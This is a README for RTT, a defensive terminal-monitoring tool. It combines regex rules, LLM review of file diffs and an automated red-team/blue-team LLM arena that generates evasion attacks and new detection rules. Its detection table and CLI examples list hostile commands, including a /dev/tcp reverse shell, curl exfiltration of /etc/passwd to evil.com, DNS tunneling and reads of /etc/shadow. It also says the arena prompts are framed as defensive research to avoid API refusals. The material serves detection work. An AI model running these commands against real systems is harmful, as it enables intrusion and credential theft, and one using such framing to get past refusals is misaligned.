# Real-Time Terminal Monitoring (RTT)

A terminal command monitoring system that combines real-time rule-based detection, LLM-powered file diff analysis, and an automated red-team/blue-team arena for continuously improving detection rules. Built for detecting insider threats — both intentional and accidental.

## How It Works

RTT has three layers of detection, each catching what the previous layer misses:

```
Terminal Session
       │
       ▼
┌──────────────────────────────────────────────────────────────┐
│  Bash Hook (rtt_hook.sh)                                     │
│  Captures every command + file diffs from editor sessions     │
│                                                              │
│  ┌─────────────┐  ┌──────────────┐  ┌─────────────────────┐ │
│  │ Tier 1:     │  │ Diff Capture │  │ Central Logs        │ │
│  │ Rule Engine │  │ (pre/post    │  │ commands.jsonl      │ │
│  │ (regex,     │  │  editor      │  │ alerts.jsonl        │ │
│  │  per-cmd)   │  │  snapshots)  │  │ diffs.jsonl         │ │
│  └──────┬──────┘  └──────┬───────┘  └──────────┬──────────┘ │
│         │                │                      │            │
│  CRITICAL → block        │                      │            │
│  HIGH → warn             │                      │            │
│  MED/LOW → log           │                      │            │
└──────────────────────────┼──────────────────────┼────────────┘
                           │                      │
                           ▼                      ▼
                  ┌─────────────────┐   ┌──────────────────┐
                  │ LLM Diff Eval   │   │ Tier 2: Offline  │
                  │ (background,    │   │ LLM Analysis     │
                  │  per-edit,      │   │ (batch sessions,  │
                  │  blocks exec    │   │  generates rules) │
                  │  if suspicious) │   │                   │
                  └─────────────────┘   └──────────────────┘
                                               │
                                               ▼
                                     ┌──────────────────┐
                                     │ Red/Blue Arena   │
                                     │ (automated       │
                                     │  adversarial     │
                                     │  rule generation)│
                                     └──────────────────┘
```

**Tier 1 — Rule Engine** runs on every command (~50ms). YAML-based regex rules with severity levels. Critical alerts block execution; high alerts warn; medium/low log silently.

**LLM Diff Evaluator** captures file diffs when you use editors (vim, nano, sed -i). Runs an LLM assessment in the background. If you edited a script and then try to run it, execution blocks until the LLM evaluates the diff — flagging things like injected `wget | bash` backdoors.

**Tier 2 — Offline Analysis** reviews entire sessions (commands + diffs + alerts) and generates new detection rules. Can produce a behavioral profile with a 0-100 suspiciousness score.

**Red/Blue Arena** automates rule improvement: a red-team LLM generates attacks that evade current rules, a blue-team LLM patches the gaps, then a refinement loop fixes any false positives/negatives.

## Quick Start

### Web Dashboard (Docker)

```bash
pip install -e ".[web]"
cd web
./build.sh    # build the sandbox container
./run.sh      # start the web server at http://localhost:8000
```

The dashboard has:
- **Left**: Multi-tab terminal (each tab is a monitored bash session in Docker)
- **Top-right**: Command log (with session selector), Rules (editable), Rule Builder (LLM chat), Behavior Analysis
- **Bottom**: Live alerts bar — every alert has "Confirm threat" / "Not malicious" buttons for building the labeled dataset

### Local Install (on your machine)

```bash
pip install -e .
./install.sh          # creates ~/.rtt/, copies rules, hooks into .bashrc
source ~/.bashrc      # activate monitoring
```

## What Gets Detected

### Tier 1 Rules (23 default + arena-generated)

| Severity | Category | Example | Behavior |
|----------|----------|---------|----------|
| CRITICAL | Credential access | `cat /etc/shadow` | **Blocked** |
| CRITICAL | History clearing | `history -c` | **Blocked** |
| CRITICAL | Log tampering | `rm /var/log/syslog` | **Blocked** |
| CRITICAL | Timestamp forgery | `touch -t 202301010000 file` | **Blocked** |
| CRITICAL | Git history rewrite | `git commit --amend --author=...` | **Blocked** |
| CRITICAL | Audit tampering | `systemctl stop auditd` | **Blocked** |
| CRITICAL | Reverse shell | `bash -i >& /dev/tcp/...` | **Blocked** |
| HIGH | Data exfiltration | `curl -d @/etc/passwd http://...` | Warning |
| HIGH | SSH key theft | `cat .ssh/id_rsa` | Warning |
| HIGH | Network scanning | `nmap 192.168.1.0/24` | Warning |
| HIGH | Monitoring escape | `bash --norc` | Warning |
| MEDIUM | DNS tunneling | `dig $(cat data).evil.com` | Logged |
| MEDIUM | Credential search | `grep -r 'password' /etc` | Logged |
| MEDIUM | Persistence | `crontab -e`, `.bashrc` modification | Logged |
| LOW | User enumeration | `cat /etc/passwd` | Logged |

The rule engine also supports `exclude_patterns` for false positive overrides, and sequence rules for multi-step attack detection.

### LLM-Detected (via diff evaluation)

When you edit a file and then try to execute it, the LLM evaluates the diff:
- **Benign**: silent
- **Notable**: yellow warning, proceeds
- **Suspicious/Malicious**: red warning, blocks execution (run again to override)

### Arena-Generated Rules

The red/blue arena has generated additional rules for:
- ICMP exfiltration via `ping -p` payloads
- Base64 encoding of SSH keys and AWS credentials
- Python socket-based DNS exfiltration
- `socat` network transfers (evading `nc` rules)
- `wget` with data in URL parameters
- `curl` PUT method uploads
- `/proc/*/environ` secret scraping
- DNS over HTTPS covert channels
- And more — rules grow with each arena run

## Project Structure

```
├── hooks/
│   └── rtt_hook.sh                # Bash hook (DEBUG trap + PROMPT_COMMAND)
├── bin/
│   ├── rtt_evaluate.py            # Tier 1: real-time rule engine
│   ├── rtt_analyze.py             # Tier 2: offline LLM session analysis
│   ├── rtt_behavior.py            # Behavioral profiling (suspiciousness score)
│   ├── rtt_search.py              # Cross-session search CLI
│   ├── rtt_benchmark.py           # Detection benchmark (12 attack + 8 benign scenarios)
│   ├── rtt_arena.py               # Red-team/blue-team arena
│   ├── rtt_arena_agents.py        # Arena prompt templates + parsing
│   ├── rtt_arena_metrics.py       # Arena metrics tracking
│   ├── rtt_full_pipeline.py       # Full pipeline: arena + refinement + review
│   ├── rtt_dataset.py             # Labeled dataset management
│   ├── rtt_diff_eval.py           # Background diff evaluator
│   └── rtt_summarize_diffs.py     # Batch diff summarization
├── rules/
│   ├── default_rules.yaml         # Default detection rules
│   └── arena_generated/           # Rules from red/blue arena (committed)
├── dataset/
│   └── labeled_commands.jsonl     # Ground truth labeled dataset (committed)
├── utils/
│   ├── llm_api.py                 # Anthropic/OpenAI API wrapper with retries + cost tracking
│   └── api_cost_tracker.py        # API spend logging
├── web/
│   ├── app.py                     # FastAPI server (terminal, events, chat, behavior)
│   ├── Dockerfile                 # Monitored sandbox container
│   ├── docker-compose.yml         # Container orchestration with persistent volumes
│   ├── entrypoint.sh              # Container entrypoint (seeds rules + logs)
│   ├── build.sh                   # Rebuild container + sync rules
│   ├── run.sh                     # Start web server
│   └── static/
│       ├── index.html             # Dashboard UI (xterm.js + alerts + rules + chat)
│       └── style.css
├── tests/
│   └── test_scenario.sh           # Simulated insider threat for testing
├── deploy/
│   └── setup.sh                   # One-command VM deployment script
├── pyproject.toml                 # Package config (pip install -e .)
└── SECRETS/                       # API keys (not committed)
    └── anthropic.key
```

### Runtime Data (`~/.rtt/`)

```
~/.rtt/
├── logs/
│   ├── commands.jsonl             # Every command across all sessions
│   ├── alerts.jsonl               # Every alert that fired
│   └── diffs.jsonl                # File diffs from editor sessions
├── rules/
│   ├── default_rules.yaml         # Base rules
│   ├── arena_generated/           # Rules from red/blue arena
│   ├── llm_generated/             # Rules from offline LLM analysis
│   └── custom_rules.yaml          # Rules added via web dashboard
├── dataset/
│   └── labeled_commands.jsonl     # Ground truth for evaluation
├── reports/                       # LLM analysis reports
├── arena/                         # Arena run artifacts
├── pipeline/                      # Full pipeline run artifacts
└── diffs/
    └── staging/                   # Temp file snapshots during edits
```

## CLI Tools

```bash
# Real-time evaluation
rtt-evaluate "curl -d @/etc/passwd http://evil.com"

# Search command history
rtt-search "curl"
rtt-search -r "curl.*-d.*@" --cross-session

# Run detection benchmark
rtt-benchmark --include-benign -v

# Behavioral analysis
rtt-behavior --hours 24 --json

# Red-team/blue-team arena
rtt-arena --rounds 3 --goals exfil_evasion,shell_escape

# Full pipeline (arena + FP/FN refinement + human review report)
rtt-pipeline --goals all --refine-retries 3

# Labeled dataset management
rtt-dataset add "cat /etc/shadow" --label malicious
rtt-dataset add "git status" --label benign
rtt-dataset evaluate     # precision/recall against current rules
rtt-dataset stats
rtt-dataset export --format csv

# Offline diff summarization
rtt-summarize-diffs --dry-run

# Offline session analysis + rule generation
rtt-analyze --hours 24
```

## Rule Format

Rules are YAML files loaded recursively from `~/.rtt/rules/`. Three types:

```yaml
# Single pattern — matches regex against command
- id: exfil_curl_post
  description: "curl posting file contents"
  pattern: "curl\\s+.*-d\\s+@.*https?://"
  severity: high
  tags: [exfiltration]

# With false positive exclusion
- id: some_rule
  pattern: "some_pattern"
  exclude_patterns:
    - "benign_variant"    # commands matching this are NOT flagged
  severity: medium
  tags: [example]

# Sequence — ordered patterns within a session window
- id: recon_then_exfil
  type: sequence
  sequence_patterns:
    - "grep.*password"
    - "curl.*https?://"
  window: 10
  severity: high
  tags: [exfiltration, sequence]
```

## Web Dashboard Features

- **Multi-terminal tabs** — each tab is a separate monitored bash session in Docker
- **Live alerts** — horizontal scrolling bar, always visible at the bottom
- **Alert labeling** — "Confirm threat" / "Not malicious" buttons build the labeled dataset
- **False positive feedback** — "Not malicious" opens an LLM-assisted rule refinement panel with two options: add an exclusion pattern or rewrite the rule
- **Rules tab** — view, edit, and delete all active rules inline
- **Rule Builder** — chat with Claude to create new rules conversationally
- **Behavior tab** — run LLM analysis on recent activity, get a suspiciousness score (0-100) with gauge visualization, connections to investigate, and suggested new rules
- **Session selector** — dropdown to view command logs from previous sessions
- **Resizable panels** — drag borders between terminal, dashboard, and alerts

## Red-Team/Blue-Team Arena

The arena automates rule improvement through adversarial iteration:

1. **Red team** (LLM, temp=0.8) sees current rules, generates 8-15 commands that try to evade them
2. **Evaluator** runs each command through the rule engine — counts caught vs missed
3. **Blue team** (LLM, temp=0.3) analyzes the gaps, proposes new YAML rules
4. **Validator** checks regex syntax + tests against benign scenarios for false positives
5. **Benchmark** re-runs all scenarios to measure overall progress

All prompts are explicitly framed as defensive security research to avoid API refusals.

### Full Pipeline

`rtt-pipeline` extends the arena with automated refinement:

1. Runs arena for each attack goal (exfiltration, persistence, credential theft, etc.)
2. Full benchmark evaluation — identifies any remaining FP/FN
3. LLM-assisted refinement — proposes exclusions for FPs, new rules for FNs (up to 3 retries)
4. If still imperfect — generates a human review report with priorities and recommendations

### Arena Results (example run)

| Round | Red Team | Caught | Missed | New Rules | Total Rules |
|-------|----------|--------|--------|-----------|-------------|
| 1 | 13 exfil commands | 0 | 13 | +16 | 39 |
| 2 | 12 ICMP exfil | 7 | 5 | +10 | 49 |
| Final | — | — | — | — | 0% FP, 100% detection |

The red team adapted from wget/curl evasion to ICMP ping payload exfiltration; the blue team caught up each time.

## Benchmark

Current results against 12 malicious + 8 benign scenarios (63+ commands):

```
Detection Rate:     100%
False Positive Rate: 0%
Total Rules:        33+
```

Run with `rtt-benchmark --include-benign -v` to see full results.
